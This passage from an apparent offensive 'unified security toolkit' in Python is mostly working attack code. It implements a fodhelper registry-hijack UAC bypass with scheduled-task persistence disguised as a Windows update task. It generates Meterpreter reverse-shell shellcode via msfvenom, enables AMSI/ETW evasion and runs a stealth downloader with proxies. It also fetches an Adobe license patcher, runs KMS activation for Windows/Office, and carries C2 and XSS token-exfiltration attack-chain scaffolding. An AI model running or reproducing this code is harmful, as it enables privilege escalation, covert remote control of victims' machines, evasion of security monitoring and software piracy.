        kit_path = bypass_tool.generate_exploit_kit(bypass_results)
        
        print(f"\n{Fore.GREEN}[+] Unified bypass complete! Exploit kit generated at: {kit_path}{Style.RESET_ALL}")

    elif args.command == 'uac_bypass':
        # Enable stealth mode if requested
        if args.stealth or getattr(args, 'stealth', False):
            print(f"{Fore.CYAN}[*] Enabling stealth mode (AMSI/ETW bypass)...{Style.RESET_ALL}")
            EDREvasion.enable_stealth_mode()
            print(f"{Fore.GREEN}[+] Stealth mode enabled{Style.RESET_ALL}")
        
        print(f"{Fore.GREEN}[*] Executing UAC bypass via {args.method}...{Style.RESET_ALL}")
        
        # Import UAC bypass engine (create if not exists)
        try:
            if os.name == 'nt':
                import winreg
                payload_path = Path(args.payload).resolve()
                
                if not payload_path.exists():
                    print(f"{Fore.RED}[!] Payload file not found: {payload_path}{Style.RESET_ALL}")
                    
                    # Try to compile .py to .exe if it's a Python file
                    if args.payload.endswith('.py'):
                        print(f"{Fore.YELLOW}[*] Attempting to compile Python payload to .exe...{Style.RESET_ALL}")
                        # Use PyInstaller if available
                        try:
                            result = subprocess.run([
                                'pyinstaller', '--onefile', '--noconsole', args.payload
                            ], capture_output=True, timeout=60)
                            if result.returncode == 0:
                                # Find generated exe
                                dist_dir = Path('dist')
                                if dist_dir.exists():
                                    exe_files = list(dist_dir.glob('*.exe'))
                                    if exe_files:
                                        payload_path = exe_files[0]
                                        print(f"{Fore.GREEN}[+] Compiled to: {payload_path}{Style.RESET_ALL}")
                        except FileNotFoundError:
                            print(f"{Fore.YELLOW}[!] PyInstaller not found. Using Python payload directly.{Style.RESET_ALL}")
                            payload_path = Path(args.payload)
                
                # Execute UAC bypass based on method
                if args.method == 'fodhelper':
                    key_path = r"Software\Classes\ms-settings\Shell\Open\command"
                    key_path = r"Software\Classes\ms-settings\shell\open\command"
                    try:
                        with winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path) as key:
                            winreg.SetValue(key, "", winreg.REG_SZ, str(payload_path))
                            winreg.SetValue(key, None, winreg.REG_SZ, str(payload_path))
                            winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
                        
                        print(f"{Fore.GREEN}[+] Registry hijacked. Launching fodhelper...{Style.RESET_ALL}")
                        time.sleep(1)
                        subprocess.call([r"C:\Windows\System32\fodhelper.exe"], shell=False)
                        print(f"{Fore.GREEN}[+] UAC bypass executed. Payload should be running as admin.{Style.RESET_ALL}")
                        
                        # Cleanup registry
                        try:
                            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, key_path)
                        except:
                            pass
                            
                        # Install persistence if requested
                        if args.persist:
                            print(f"{Fore.CYAN}[*] Installing persistence via scheduled task...{Style.RESET_ALL}")
                            task_name = "WindowsUpdateMaintenance"
                            cmd = f'schtasks /create /tn "{task_name}" /tr "{payload_path}" /sc onlogon /f /rl highest'
                            subprocess.run(cmd, shell=True, capture_output=True)
                            print(f"{Fore.GREEN}[+] Persistence installed as scheduled task: {task_name}{Style.RESET_ALL}")
                            
                    except Exception as e:
                        print(f"{Fore.RED}[!] UAC bypass failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"{Fore.YELLOW}[!] UAC method '{args.method}' not yet implemented. Use 'fodhelper'.{Style.RESET_ALL}")
            else:
                print(f"{Fore.YELLOW}[!] UAC bypass only available on Windows{Style.RESET_ALL}")
        except Exception as e:
            print(f"{Fore.RED}[!] Error during UAC bypass: {e}{Style.RESET_ALL}")
    
    elif args.command == 'payload':
        if args.payload_command == 'generate':
            print(f"{Fore.GREEN}[*] Generating shellcode from: {args.exe_path}{Style.RESET_ALL}")
            
            if args.donut:
                try:
                    # Use Donut for shellcode generation
                    result = subprocess.run([
                        'donut', '-f', '1', '-o', args.output, args.exe_path, '-a', '2'  # x64
                    ], capture_output=True, timeout=120)
                    
                    if result.returncode == 0:
                        print(f"{Fore.GREEN}[+] Shellcode generated: {args.output}{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Donut failed: {result.stderr.decode('utf-8', errors='ignore')}{Style.RESET_ALL}")
                except FileNotFoundError:
                    print(f"{Fore.YELLOW}[!] Donut not found. Install from: https://github.com/TheWover/donut{Style.RESET_ALL}")
            else:
                # Fallback if --donut is not used
                print(f"{Fore.YELLOW}[!] --donut flag not specified. Creating basic shellcode wrapper...{Style.RESET_ALL}")
                # Create a basic wrapper
                with open(args.output, 'wb') as f:
                    # Generate real shellcode using msfvenom as fallback
                    try:
                        # Try to generate real shellcode with msfvenom
                        msfvenom_cmd = [
                            'msfvenom', '-p', 'windows/x64/meterpreter/reverse_tcp',
                            f'LHOST={args.lhost}', f'LPORT={args.lport}',
                            '-f', 'raw', '-o', '/dev/stdout'
                        ]
                        result = subprocess.run(msfvenom_cmd, capture_output=True)
                        if result.returncode == 0 and result.stdout:
                            f.write(result.stdout)
                            print(f"{Fore.GREEN}[+] Real shellcode generated with msfvenom{Style.RESET_ALL}")
                        else:
                            # Fallback to basic reverse shell stub
                            f.write(b'\x48\x31\xc0\x48\x31\xdb\x48\x31\xc9\x48\x31\xd2')  # Basic x64 stub
                            print(f"{Fore.YELLOW}[!] Basic shellcode stub created. Install msfvenom for full payloads.{Style.RESET_ALL}")
                    except FileNotFoundError:
                        # msfvenom not found, use basic stub
                        f.write(b'\x48\x31\xc0\x48\x31\xdb\x48\x31\xc9\x48\x31\xd2')  # Basic x64 stub
                        print(f"{Fore.YELLOW}[!] msfvenom not found. Basic shellcode stub created.{Style.RESET_ALL}")
            
        elif args.payload_command == 'execute':
            print(f"{Fore.GREEN}[*] Executing shellcode from: {args.shellcode_path}{Style.RESET_ALL}")
            
            if args.method == 'uac':
                # Execute via UAC bypass
                subprocess.run([sys.executable, __file__, 'uac_bypass', 
                              '--payload', args.shellcode_path, '--method', 'fodhelper'])
            elif args.method == 'direct':
                # Direct execution (simplified - production would use VirtualAlloc + CreateThread)
                print(f"{Fore.YELLOW}[!] Direct shellcode execution requires kernel-level operations.{Style.RESET_ALL}")
                print(f"{Fore.CYAN}[*] Use --method uac for elevated execution.{Style.RESET_ALL}")
            elif args.method == 'inject':
                print(f"{Fore.YELLOW}[!] Process injection not yet implemented.{Style.RESET_ALL}")
    
    elif args.command == 'dashboard':
        # Interactive TUI Dashboard
        try:
            from textual.app import App
            from textual.widgets import Header, Footer
            
            class ToolkitDashboard(App):
                """Interactive dashboard for unified toolkit"""
                
                async def on_mount(self):
                    self.title = "Unified Security Toolkit Dashboard"
                    
                async def on_key(self, event):
                    if event.key == "q":
                        await self.action_quit()
            
            if RICH_AVAILABLE:
                print(f"{Fore.GREEN}[*] Launching TUI dashboard...{Style.RESET_ALL}")
                try:
                    app = ToolkitDashboard()
                    app.run()
                except ImportError:
                    print(f"{Fore.YELLOW}[!] Textual not installed. Install with: pip install textual{Style.RESET_ALL}")
                    print(f"{Fore.CYAN}[*] Falling back to Rich-based dashboard...{Style.RESET_ALL}")
                    # Fallback to Rich console
                    if console:
                        console.print(Panel.fit(
                            "[bold cyan]Unified Toolkit Dashboard[/bold cyan]",
                            border_style="cyan"
                        ))
                        console.print("Dashboard mode (Rich console)")
            else:
                print(f"{Fore.YELLOW}[!] Rich not available for dashboard{Style.RESET_ALL}")
        except ImportError:
            print(f"{Fore.YELLOW}[!] Dashboard requires 'textual' package. Install with: pip install textual{Style.RESET_ALL}")
    
    elif args.command == 'c2':
        c2_cmd = getattr(args, 'c2_command', 'start')  # Get the c2 subcommand
        if c2_cmd == 'start':
            print(f"{Fore.GREEN}[*] Starting C2 server ({args.type}) on port {args.port}...{Style.RESET_ALL}")
            
            if args.type == 'dns':
                print(f"{Fore.CYAN}[*] DNS-based C2 requires domain: {args.domain or 'not set'}{Style.RESET_ALL}")
                print(f"{Fore.YELLOW}[!] DNS C2 server implementation requires dnslib package{Style.RESET_ALL}")
            elif args.type == 'https':
                print(f"{Fore.CYAN}[*] HTTPS C2 server starting on port {args.port}...{Style.RESET_ALL}")
                # In production, this would start an HTTPS server
                print(f"{Fore.GREEN}[+] C2 server framework ready. Full implementation requires Flask/FastAPI.{Style.RESET_ALL}")
            elif args.type == 'websocket':
                print(f"{Fore.CYAN}[*] WebSocket C2 server starting...{Style.RESET_ALL}")
                print(f"{Fore.GREEN}[+] C2 server framework ready.{Style.RESET_ALL}")
        elif c2_cmd == 'stop':
            print(f"{Fore.YELLOW}[*] Stopping C2 server...{Style.RESET_ALL}")
            # In production, this would stop the running server
            print(f"{Fore.GREEN}[+] C2 server stopped.{Style.RESET_ALL}")
        elif c2_cmd == 'status':
            print(f"{Fore.CYAN}[*] C2 server status:{Style.RESET_ALL}")
            print(f"  Type: {args.type}")
            print(f"  Port: {args.port}")
            print(f"  Domain: {args.domain or 'Not set'}")
            print(f"  Status: Not implemented - framework ready")
    
    elif args.command == 'exploit':
        print(f"{Fore.GREEN}[*] Searching for exploit: {args.cve_or_id}{Style.RESET_ALL}")
        
        # Check if it's a CVE or Exploit-DB ID
        is_cve = args.cve_or_id.startswith('CVE-')
        
        if is_cve:
            print(f"{Fore.CYAN}[*] CVE detected. Searching Exploit-DB and NVD...{Style.RESET_ALL}")
            # In production, this would:
            # 1. Query NVD for CVE details
            # 2. Search Exploit-DB for exploits
            # 3. Download and patch exploit with target
            # 4. Execute via pwn workflow
            print(f"{Fore.YELLOW}[!] CVE exploit automation requires Exploit-DB API integration{Style.RESET_ALL}")
        else:
            print(f"{Fore.CYAN}[*] Exploit-DB ID detected: {args.cve_or_id}{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}[!] Exploit-DB integration requires API key or web scraping{Style.RESET_ALL}")
    
    elif args.command == 'report':
        print(f"{Fore.GREEN}[*] Generating {args.format.upper()} report with MITRE ATT&CK mapping...{Style.RESET_ALL}")
        
        # Load input data
        input_data = {}
        if args.input:
            with open(args.input, 'r') as f:
                input_data = json.load(f)
        else:
            # Look for latest pwn/scan results
            import glob
            report_files = glob.glob("pull_reports/*.json")
            if report_files:
                latest = max(report_files, key=os.path.getctime)
                with open(latest, 'r') as f:
                    input_data = json.load(f)
        
        # Generate MITRE ATT&CK mapped report
        from mitre_attack_reporter import generate_mitre_report
        report_path = generate_mitre_report(input_data, args.format, args.output)
        
        if report_path:
            print(f"{Fore.GREEN}[+] Report generated: {report_path}{Style.RESET_ALL}")
        else:
            print(f"{Fore.YELLOW}[!] Report generation requires mitre_attack_reporter module{Style.RESET_ALL}")

    # Check for plugin commands
    elif args.command == 'universal_bypass':
        # Handle universal_license_bypass plugin
        try:
            from universal_license_bypass import handle_command as universal_bypass_handler
            universal_bypass_handler(args)
        except ImportError:
            print(f"{Fore.RED}[!] universal_license_bypass not available{Style.RESET_ALL}")
    
    elif args.command in plugin_manager.commands:
        plugin_manager.execute_plugin_command(args.command, args)

    elif args.command == 'download':
        # --- Production-grade Download Command ---
        # --- NEW: Handle Download Command ---
        async def download_file(url, output_path=None, silent=False, stealth=False):
            """Downloads a file from a URL with stealth options, proxy support, and resume capability."""
            if not silent:
                print(f"{Fore.GREEN}[*] Downloading from: {url}{Style.RESET_ALL}")

            # Enable stealth mode if requested
            if stealth:
                if not silent:
                    print(f"{Fore.CYAN}[*] Stealth mode enabled: Using rotated headers, delays, and proxy.{Style.RESET_ALL}")
                stealth_results = EDREvasion.enable_stealth_mode()
                if not silent:
                    print(f"{Fore.CYAN}[*] AMSI: {'✓' if stealth_results.get('amsi') else '✗'}, ETW: {'✓' if stealth_results.get('etw') else '✗'}{Style.RESET_ALL}")

            # Get proxy configuration
            proxy_config = EDREvasion.get_proxy_config()
            proxies = None
            if proxy_config.get('enabled') and stealth:
                proxy_type = proxy_config.get('type', 'socks5')
                proxy_host = proxy_config.get('host', '127.0.0.1')
                proxy_port = proxy_config.get('port', 9050)
                proxy_url = f"{proxy_type}://{proxy_host}:{proxy_port}"
                proxies = {
                    'http://': proxy_url,
                    'https://': proxy_url
                }
                if not silent:
                    print(f"{Fore.CYAN}[*] Using proxy: {proxy_url}{Style.RESET_ALL}")

            # Rotate User-Agent
            user_agent = EDREvasion.rotate_user_agent()
            headers = {
                'User-Agent': user_agent,
                'Accept-Language': 'en-US,en;q=0.9',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
                'Accept-Encoding': 'gzip, deflate, br',
                'Referer': 'https://www.google.com/',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1'
            }
            
            try:
                # Try httpx first (async, better proxy support)
                try:
                    import httpx
                    
                    async with httpx.AsyncClient(
                        headers=headers,
                        follow_redirects=True,
                        timeout=60.0,
                        proxies=proxies
                    ) as client:
                        async with client.stream("GET", url) as response:
                            response.raise_for_status()
                            
                            # Determine output path
                            if not output_path:
                                content_disp = response.headers.get('Content-Disposition', '')
                                if 'filename=' in content_disp:
                                    fname = content_disp.split('filename=')[1].strip('"\'')
                                else:
                                    fname = url.split('/')[-1].split('?')[0]
                                    if not fname or '.' not in fname:
                                        fname = f"downloaded_file_{int(time.time())}"
                                output_path = fname
                            
                            # Check for partial download (resume support)
                            file_size = int(response.headers.get('Content-Length', 0))
                            mode = 'ab' if os.path.exists(output_path) and file_size > 0 else 'wb'
                            start_byte = os.path.getsize(output_path) if mode == 'ab' else 0
                            
                            if mode == 'ab' and start_byte > 0:
                                if not silent:
                                    print(f"{Fore.CYAN}[*] Resuming download from byte {start_byte}{Style.RESET_ALL}")
                                headers['Range'] = f'bytes={start_byte}-'
                                async with client.stream("GET", url, headers=headers) as range_response:
                                    range_response.raise_for_status()
                                    with open(output_path, mode) as f:
                                        async for chunk in range_response.aiter_bytes():
                                            f.write(chunk)
                            else:
                                with open(output_path, mode) as f:
                                    async for chunk in response.aiter_bytes():
                                        f.write(chunk)
                    
                    if not silent:
                        file_size_mb = os.path.getsize(output_path) / (1024 * 1024)
                        print(f"{Fore.GREEN}[+] Download complete. File saved to: {output_path} ({file_size_mb:.2f} MB){Style.RESET_ALL}")
                    return output_path
                    
                except ImportError:
                    # Fallback to requests
                    import requests
                    
                    session = requests.Session()
                    session.headers.update(headers)
                    
                    if proxies:
                        session.proxies.update(proxies)
                    
                    response = session.get(url, stream=True, timeout=60, allow_redirects=True)
                    response.raise_for_status()
                    
                    # Determine output path
                    if not output_path:
                        content_disp = response.headers.get('Content-Disposition', '')
                        if 'filename=' in content_disp:
                            fname = content_disp.split('filename=')[1].strip('"\'')
                        else:
                            fname = url.split('/')[-1].split('?')[0]
                            if not fname or '.' not in fname:
                                fname = f"downloaded_file_{int(time.time())}"
                        output_path = fname
                    
                    # Write file
                    with open(output_path, 'wb') as f:
                        for chunk in response.iter_content(chunk_size=8192):
                            if chunk:
                                f.write(chunk)
                    
                    if not silent:
                        file_size_mb = os.path.getsize(output_path) / (1024 * 1024)
                        print(f"{Fore.GREEN}[+] Download complete. File saved to: {output_path} ({file_size_mb:.2f} MB){Style.RESET_ALL}")
                    return output_path
                    
            except Exception as e:
                error_msg = str(e)
                if not silent:
                    print(f"{Fore.RED}[!] Download failed: {error_msg}{Style.RESET_ALL}")
                # Try to clean up partial file
                try:
                    if output_path and os.path.exists(output_path) and os.path.getsize(output_path) == 0:
                        os.remove(output_path)
                except:
                    pass
                raise
        
        asyncio.run(download_file(args.url, args.output, args.silent, args.stealth or getattr(args, 'stealth', False)))

    elif args.command == 'setup':
        # --- NEW: Handle Setup Command ---
        async def setup_tools(tool_name: str, force_download: bool, custom_url: Optional[str]):
            """Downloads and places required external tools."""
            
            # Define tool configurations
            # NOTE: The URL is a placeholder based on common community distribution patterns.
            # You may need to update it if the source changes.
            tools_config = {
                'amtemu': {
                    'url': 'https://github.com/painter/Adobe-AMTEmu-0.92/releases/download/v0.9.2/amtemu.v0.9.2-painter.exe',
                    'filename': 'amtemu.v0.9.2-painter.exe',
                    'description': 'Adobe Universal Patcher (AMTEmu)'
                }
            }

            targets_to_setup = list(tools_config.keys()) if tool_name == 'all' else [tool_name]
            
            for tool in targets_to_setup:
                if tool in tools_config:
                    config = tools_config[tool]
                    print(f"{Fore.CYAN}[*] Setting up: {config['description']}{Style.RESET_ALL}")

                    # Determine destination path (in the same directory as the toolkit)
                    dest_path = Path(__file__).parent / config['filename']

                    if dest_path.exists() and not force_download:
                        print(f"{Fore.YELLOW}[!] Tool '{config['filename']}' already exists. Use --force to re-download.{Style.RESET_ALL}")
                        continue

                    # Use custom URL if provided, otherwise use default
                    download_url = custom_url or config['url']
                    
                    try:
                        # Use the existing download_file function for a robust download
                        await download_file(download_url, str(dest_path), silent=False, stealth=args.stealth)
                        if dest_path.exists():
                            print(f"{Fore.GREEN}[+] Successfully downloaded and placed '{config['filename']}' in the toolkit directory.{Style.RESET_ALL}")
                        else:
                            print(f"{Fore.RED}[!] Download failed. File not found at destination.{Style.RESET_ALL}")
                    except Exception as e:
                        print(f"{Fore.RED}[!] An error occurred while downloading {config['filename']}: {e}{Style.RESET_ALL}")
                        print(f"{Fore.YELLOW}    Please check the URL or your network connection. You can provide a custom URL with --url.{Style.RESET_ALL}")

        # Run the setup process
        asyncio.run(setup_tools(args.tool, args.force, args.url))

    elif args.command == 'add_key':
        # --- NEW: Handle Add Key Command ---
        keys_file_path = Path(__file__).parent / 'ALL_VALID_KEYS.json'
        
        try:
            if keys_file_path.exists():
                with open(keys_file_path, 'r', encoding='utf-8') as f:
                    all_keys = json.load(f)
            else:
                all_keys = []

            # Check for duplicates
            key_exists = any(entry.get('key') == args.key for entry in all_keys)
            if key_exists:
                print(f"{Fore.YELLOW}[!] Key '{args.key}' already exists in the database.{Style.RESET_ALL}")
            else:
                new_entry = {
                    'service': args.service.lower(),
                    'key': args.key
                }
                all_keys.append(new_entry)
                
                with open(keys_file_path, 'w', encoding='utf-8') as f:
                    json.dump(all_keys, f, indent=2)
                print(f"{Fore.GREEN}[+] Successfully added key for '{args.service}': {args.key}{Style.RESET_ALL}")
        except Exception as e:
            print(f"{Fore.RED}[!] Error adding key: {e}{Style.RESET_ALL}")

    # Enable stealth mode globally if requested
    if getattr(args, 'stealth', False):
        EDREvasion.enable_stealth_mode()

    # --- NEW: Command Handlers ---
    if hasattr(args, 'func'):
        # This allows plugins and new commands to set their own handler
        asyncio.run(args.func(args))
    else:
        # Fallback for original commands if they don't use the new handler pattern
        # (This part can be removed as commands are migrated to the new pattern)
        pass
        
    print(f"\n{Fore.GREEN}Toolkit operation finished.{Style.RESET_ALL}")

async def handle_pwn_mode(args):
    """Handler for the new 'pwn' command, integrating master_bypass_controller."""
    if not MASTER_CONTROLLER_AVAILABLE:
        print(f"{Fore.RED}[!] MasterBypassController module not available. Cannot run 'pwn' mode.{Style.RESET_ALL}")
        return

    print(f"{Fore.RED}{Style.BRIGHT}[*] INITIATING AUTOMATED PWNAGE WORKFLOW (MASTER CONTROLLER){Style.RESET_ALL}")
    
    controller = MasterBypassController(
        c2_host=args.c2_host,
        c2_port=args.c2_port,
        stealth_mode=args.stealth
    )
    
    try:
        controller.execute_master_operation()
        # Keep alive logic for C2
        if controller.c2_thread and controller.c2_thread.is_alive():
            print(f"\n{Fore.CYAN}[*] Master Controller is running. C2 is active.{Style.RESET_ALL}")
            print(f"{Fore.CYAN}[*] Press Ctrl+C to exit...{Style.RESET_ALL}")
            controller.c2_thread.join()
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Master operation interrupted by user.{Style.RESET_ALL}")
    finally:
        controller.cleanup_operation()

async def handle_interactive_mode(args):
    """Handler for the new 'interactive' command, integrating gentle_bypass_controller."""
    if not GentleBypassController:
        print(f"{Fore.RED}[!] GentleBypassController module not available. Cannot run 'interactive' mode.{Style.RESET_ALL}")
        return
    
    print(f"{Fore.CYAN}[*] STARTING INTERACTIVE BYPASS SESSION (GENTLE CONTROLLER){Style.RESET_ALL}")
    controller = GentleBypassController()
    controller.run_interactive_session()

async def handle_kms_activation(args):
    """Handler for the new 'activate_kms' command."""
    if not UNIVERSAL_LICENSE_BYPASS_AVAILABLE or not KMSActivator:
        print(f"{Fore.RED}[!] KMSActivator module not available. Cannot run KMS activation.{Style.RESET_ALL}")
        return

    activator = KMSActivator(stealth=args.stealth)
    products_to_activate = []
    if args.windows:
        products_to_activate.append("windows_11_pro")
    if args.office:
        products_to_activate.append("office_2021_professional_plus")
    if args.product:
        products_to_activate.append(args.product)

    if not products_to_activate:
        print(f"{Fore.YELLOW}[!] No products specified for activation. Use --windows, --office, or --product.{Style.RESET_ALL}")
        return

    activator.auto_activate_all(products=products_to_activate)

def generate_attack_chain_visualization(attack_chain: dict):
    """Generate interactive visualization of the attack chain using rich"""
    if not RICH_AVAILABLE:
        # Fallback to text output
        print(f"\n{'='*60}")
        print("ATTACK CHAIN VISUALIZATION")
        print(f"{'='*60}")
        print(f"Phase 1: OSINT Reconnaissance")
        print(f"  Target: {attack_chain.get('osint_target', 'N/A')}")
        print(f"Phase 2: Vulnerability Discovery")
        print(f"  Type: {attack_chain.get('vulnerability', 'N/A')}")
        print(f"  URL: {attack_chain.get('target_url', 'N/A')}")
        print(f"Phase 3: AI Prioritization")
        print(f"Phase 4: Exploit Construction")
        print(f"  PoC: {attack_chain.get('payload_file', 'N/A')}")
        return
    
    try:
        console.print("\n")
        console.print(Panel.fit(
            "[bold cyan]ATTACK CHAIN VISUALIZATION[/bold cyan]",
            border_style="cyan"

        ))
        
        # Create tree visualization
        tree = Tree("🎯 [bold]Full Attack Chain[/bold]")
        
        # Phase 1: OSINT - Use .get() with defaults
        osint_branch = tree.add("📡 [yellow]Phase 1: OSINT Reconnaissance[/yellow]")
        osint_target = attack_chain.get('osint_target') or attack_chain.get('target', 'N/A')
        osint_branch.add(f"📧 Target Email: [bold]{osint_target}[/bold]")
        osint_branch.add("🔍 Source: Social Media Scraper")
        
        # Phase 2: Vulnerability Discovery
        vuln_branch = tree.add("🔓 [yellow]Phase 2: Vulnerability Discovery[/yellow]")
        vuln_type = attack_chain.get('vulnerability') or attack_chain.get('vuln_type', 'N/A')
        target_url = attack_chain.get('target_url') or attack_chain.get('url', 'N/A')
        vuln_branch.add(f"🐛 Type: [bold red]{vuln_type}[/bold red]")
        vuln_branch.add(f"🌐 Target URL: {target_url}")
        vuln_branch.add("🔍 Source: Web Vulnerability Scanner")
        
        # Phase 3: AI Fusion
        ai_branch = tree.add("🧠 [yellow]Phase 3: AI Prioritization[/yellow]")
        ai_branch.add("🤖 Analysis: Universal App Analyzer (Ollama)")
        ai_branch.add("📊 Confidence: High")
        
        # Phase 4: Exploit Construction
        exploit_branch = tree.add("💣 [yellow]Phase 4: Exploit Construction[/yellow]")
        exploit_branch.add("📝 Payload: XSS Session Token Exfiltration")
        poc_file = attack_chain.get('payload_file') or attack_chain.get('poc_file', 'N/A')
        exploit_branch.add(f"📄 PoC File: {poc_file}")
        
        console.print(tree)
        
        # Create summary table
        table = Table(title="Attack Chain Summary", show_header=True, header_style="bold magenta")
        table.add_column("Phase", style="cyan", no_wrap=True)
        table.add_column("Component", style="green")
        table.add_column("Output", style="yellow")
        
        table.add_row("1. OSINT", "Social Media Scraper", osint_target)
        table.add_row("2. Vulnerability", "Web Scanner", vuln_type)
        table.add_row("3. AI Analysis", "Ollama Fusion", "Prioritized exploit vector")
        table.add_row("4. Exploit", "Payload Generator", "XSS PoC created")
        
        console.print("\n")
        console.print(table)
        console.print("\n")
    except Exception as e:
        # Fallback on any error
        print(f"[!] Visualization error: {e}")
        print(f"Attack Chain: {attack_chain}")

def generate_final_report_graph(all_results: dict):
    """Generate a final graphical report showing relationships between target, emails, vulnerabilities, and exploit vector"""
    if not RICH_AVAILABLE:
        # Fallback text output
        print(f"\n{'='*60}")
        print("FINAL ATTACK FLOW REPORT")
        print(f"{'='*60}")
        target = all_results.get('target') or all_results.get('target_url', 'N/A')
        print(f"Target: {target}")
        
        osint_data = all_results.get('osint_data', {})
        if osint_data.get('emails'):
            print(f"\nOSINT: {len(osint_data['emails'])} emails found")
        
        vulnerabilities = all_results.get('vulnerabilities', [])
        if vulnerabilities:
            print(f"Vulnerabilities: {len(vulnerabilities)} found")
        
        ai_fusion = all_results.get('ai_fusion', {})
        if ai_fusion:
            print(f"AI Vector: {ai_fusion.get('exploit_vector', 'N/A')}")
        return
    
    try:
        console.print("\n")
        console.print(Panel.fit(
            "[bold green]FINAL ATTACK FLOW REPORT[/bold green]",
            border_style="green"
        ))
        
        tree = Tree("🎯 [bold]Complete Attack Chain[/bold]")
        
        # Root: Target - Use safe get with fallback
        target = all_results.get('target') or all_results.get('target_url', 'N/A')
        target_node = tree.add(f"🎯 [bold cyan]Target: {target}[/bold cyan]")
        
        # Branch: OSINT Findings - Use safe access
        osint_node = target_node.add("📡 [yellow]OSINT Reconnaissance[/yellow]")
        osint_data = all_results.get('osint_data', {})
        if isinstance(osint_data, dict):
            emails = osint_data.get('emails', [])
            if emails and isinstance(emails, list):
                max_emails = min(5, len(emails))
                for email in emails[:max_emails]:
                    if isinstance(email, dict):
                        email_str = email.get('email', str(email))
                    else:
                        email_str = str(email)
                    osint_node.add(f"📧 {email_str}")
            
            usernames = osint_data.get('usernames', [])
            if usernames and isinstance(usernames, list):
                max_users = min(5, len(usernames))
                for username in usernames[:max_users]:
                    if isinstance(username, dict):
                        user_str = username.get('username', str(username))
                    else:
                        user_str = str(username)
                    osint_node.add(f"👤 {user_str}")
        
        # Branch: Vulnerabilities - Safe iteration
        vuln_node = target_node.add("🔓 [yellow]Vulnerabilities Discovered[/yellow]")
        vulnerabilities = all_results.get('vulnerabilities', [])
        if vulnerabilities and isinstance(vulnerabilities, list):
            max_vulns = min(5, len(vulnerabilities))
            for vuln in vulnerabilities[:max_vulns]:
                if isinstance(vuln, dict):
                    vuln_type = vuln.get('type', 'Unknown')
                    vuln_url = vuln.get('url', '')
                else:
                    vuln_type = str(vuln)
                    vuln_url = ''
                vuln_node.add(f"🐛 {vuln_type} @ {vuln_url[:50]}")
        
        # Branch: AI Fusion Analysis - Safe access
        ai_node = target_node.add("🧠 [yellow]AI Vulnerability Fusion[/yellow]")
        ai_fusion = all_results.get('ai_fusion', {})
        if isinstance(ai_fusion, dict):
            ai_node.add(f"🎯 Priority Target: {ai_fusion.get('high_priority_target_url', 'N/A')}")
            exploit_vector = ai_fusion.get('exploit_vector', 'N/A')
            ai_node.add(f"🔗 Exploit Vector: [bold red]{exploit_vector}[/bold red]")
            confidence = ai_fusion.get('confidence', 0.0)
            if isinstance(confidence, (int, float)):
                ai_node.add(f"📊 Confidence: {confidence:.1%}")
        
        # Branch: Attack Chain Steps - Safe iteration
        chain_node = target_node.add("⚡ [bold magenta]Attack Chain Steps[/bold magenta]")
        attack_chain = all_results.get('attack_chain', [])
        if attack_chain and isinstance(attack_chain, list):
            for step in attack_chain:
                if isinstance(step, dict):
                    step_num = step.get('step', '?')
                    phase = step.get('phase', 'Unknown')
                    desc = step.get('description', 'N/A')
                    chain_node.add(f"  {step_num}. [{phase}] {desc}")
        else:
            chain_node.add("No attack chain generated")
        
        # Branch: Recommended Exploit - Safe access
        exploit_node = target_node.add("💣 [bold red]Recommended Exploit Vector[/bold red]")
        recommended = all_results.get('recommended_vector') or all_results.get('exploit_vector', 'N/A')
        exploit_node.add(f"🎯 {recommended}")
        
        exploit_result = all_results.get('exploit_result', {})
        if isinstance(exploit_result, dict):
            exploit_chain = exploit_result.get('attack_chain', {})
            if isinstance(exploit_chain, dict):
                exploit_node.add(f"📧 Target: {exploit_chain.get('osint_target', 'N/A')}")
                exploit_node.add(f"🐛 Vulnerability: {exploit_chain.get('vulnerability', 'N/A')}")
                poc_file = exploit_chain.get('poc_file')
                if poc_file:
                    exploit_node.add(f"📄 PoC File: {poc_file}")
        
        console.print(tree)
        
        # Create detailed summary table
        summary_table = Table(title="Attack Chain Summary", show_header=True, header_style="bold magenta")
        summary_table.add_column("Node", style="cyan", no_wrap=True)
        summary_table.add_column("Phase", style="yellow")
        summary_table.add_column("Component", style="green")
        summary_table.add_column("Output", style="white")
        
        # Add rows based on available data - Safe access
        if isinstance(osint_data, dict) and osint_data.get('emails'):
            email_count = len(osint_data['emails']) if isinstance(osint_data['emails'], list) else 0
            summary_table.add_row("1", "Recon", "Social Media Scraper", f"{email_count} emails found")
        
        if vulnerabilities and isinstance(vulnerabilities, list):
            summary_table.add_row("2", "Vulnerability", "Web Scanner", f"{len(vulnerabilities)} vulnerabilities found")
        
        if isinstance(ai_fusion, dict) and ai_fusion.get('exploit_vector'):
            summary_table.add_row("3", "AI Synthesis", "Ollama Fusion", ai_fusion.get('exploit_vector', 'N/A'))
        
        if exploit_result:
            summary_table.add_row("4", "Exploit", "Payload Generator", "XSS PoC created")
        
        console.print("\n")
        console.print(summary_table)
    except Exception as e:
        # Fallback on any error
        print(f"[!] Report generation error: {e}")
        print(f"Results summary: {json.dumps(all_results, indent=2, default=str)[:500]}")

if __name__ == "__main__":
    main()